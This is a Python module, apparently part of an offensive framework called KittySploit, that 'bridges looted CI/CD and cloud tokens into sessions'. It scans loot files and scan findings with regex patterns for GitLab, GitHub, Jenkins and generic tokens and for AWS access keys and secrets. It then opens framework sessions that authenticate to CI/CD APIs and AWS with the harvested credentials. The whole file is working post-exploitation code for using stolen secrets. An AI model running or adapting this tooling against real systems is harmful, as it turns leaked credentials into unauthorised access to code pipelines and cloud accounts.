#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Bridge looted CI/CD and cloud tokens into KittySploit sessions."""

from __future__ import annotations

import json
import re
from pathlib import Path
from typing import Any, Dict, List, Optional

from lib.c2.bind_listener_launcher import launch_bind_listener
from lib.protocols.cicd.secrets import GitlabCiSecretsScanner


class CicdTokenExtractor(GitlabCiSecretsScanner):
    """Extract platform tokens from text / scan output (inherit to add patterns)."""

    TOKEN_PATTERNS: tuple[tuple[str, str, str], ...] = (
        (r"\bglpat-[A-Za-z0-9_-]{20,}\b", "gitlab", "gitlab"),
        (r"\bghp_[A-Za-z0-9]{20,}\b", "github", "github"),
        (r"\bgho_[A-Za-z0-9]{20,}\b", "github", "github"),
        (r"(?i)\bjenkins[_-]?api[_-]?token\s*[:=]\s*['\"]?([A-Za-z0-9]{16,})", "jenkins", "jenkins"),
        (r"(?i)\b(API_TOKEN|GITLAB_TOKEN|GITHUB_TOKEN)\s*[:=]\s*['\"]?([^\s'\"#]{8,})", "generic", "auto"),
    )
    AWS_KEY_PATTERN = re.compile(r"\b(AKIA[0-9A-Z]{16})\b")
    AWS_SECRET_PATTERN = re.compile(
        r"(?i)(?:AWS_SECRET_ACCESS_KEY|aws_secret_access_key)\s*[:=]\s*['\"]?([A-Za-z0-9/+=]{20,})"
    )

    def extract_cicd_tokens(self, text: str) -> List[Dict[str, str]]:
        rows: List[Dict[str, str]] = []
        seen = set()
        blob = text or ""
        for pattern, platform, kind in self.TOKEN_PATTERNS:
            for match in re.finditer(pattern, blob):
                token = match.group(0)
                plat = platform
                if kind == "auto" and match.lastindex and match.lastindex >= 2:
                    name = match.group(1).upper()
                    token = match.group(2)
                    if "GITLAB" in name:
                        plat = "gitlab"
                    elif "GITHUB" in name:
                        plat = "github"
                elif match.lastindex and match.lastindex >= 1 and kind != "generic":
                    token = match.group(1)
                key = f"{plat}:{token[:16]}"
                if key in seen:
                    continue
                seen.add(key)
                rows.append({"platform": plat, "token": token, "source": "pattern"})
        return rows

    def extract_aws_keys(self, text: str) -> List[Dict[str, str]]:
        pairs: List[Dict[str, str]] = []
        access_keys = list(self.AWS_KEY_PATTERN.finditer(text or ""))
        if not access_keys:
            return pairs
        secret_match = self.AWS_SECRET_PATTERN.search(text or "")
        secret = secret_match.group(1) if secret_match else ""
        for match in access_keys:
            pairs.append(
                {
                    "access_key_id": match.group(1),
                    "secret_access_key": secret,
                    "source": "cicd_yaml",
                }
            )
        return pairs


class LootTokenBridge(CicdTokenExtractor):
    """Create CICD / AWS sessions from extracted credentials."""

    def parse_findings_json(self, payload: Any) -> List[Dict[str, str]]:
        text_blobs: List[str] = []
        if isinstance(payload, dict):
            text_blobs.append(json.dumps(payload))
            for finding in payload.get("findings") or []:
                text_blobs.append(json.dumps(finding))
                body = finding.get("body") or finding.get("content")
                if body:
                    text_blobs.append(str(body))
        elif isinstance(payload, list):
            text_blobs.append(json.dumps(payload))
        elif isinstance(payload, str):
            text_blobs.append(payload)
        tokens: List[Dict[str, str]] = []
        for blob in text_blobs:
            tokens.extend(self.extract_cicd_tokens(blob))
        dedup: List[Dict[str, str]] = []
        seen_keys = set()
        for row in tokens:
            key = f"{row.get('platform')}:{(row.get('token') or '')[:20]}"
            if key in seen_keys:
                continue
            seen_keys.add(key)
            dedup.append(row)
        return dedup

    def read_loot_file(self, path: Path) -> Any:
        if not path.is_file():
            return None
        raw = path.read_text(encoding="utf-8", errors="replace")
        try:
            return json.loads(raw)
        except json.JSONDecodeError:
            return raw

    def spawn_cicd_session(
        self,
        framework,
        *,
        platform: str,
        base_url: str,
        token: str = "",
        username: str = "",
        password: str = "",
        verify_ssl: bool = True,
    ) -> Optional[str]:
        from urllib.parse import urlparse

        parsed = urlparse(base_url if "://" in base_url else f"https://{base_url}")
        host = parsed.hostname or "127.0.0.1"
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        use_ssl = parsed.scheme != "http"
        return launch_bind_listener(
            framework,
            "listeners/multi/cicd_api",
            {
                "platform": platform,
                "rhost": host,
                "rport": port,
                "use_ssl": use_ssl,
                "base_url": base_url if base_url.endswith("/") else base_url + "/",
                "token": token,
                "username": username,
                "password": password,
                "verify_ssl": verify_ssl,
            },
        )

    def spawn_aws_session(
        self,
        framework,
        *,
        access_key_id: str,
        secret_access_key: str,
        region: str = "us-east-1",
        session_token: str = "",
    ) -> Optional[str]:
        return launch_bind_listener(
            framework,
            "listeners/aws/bind_api_credentials",
            {
                "aws_access_key_id": access_key_id,
                "aws_secret_access_key": secret_access_key,
                "aws_session_token": session_token,
                "aws_region": region,
            },
        )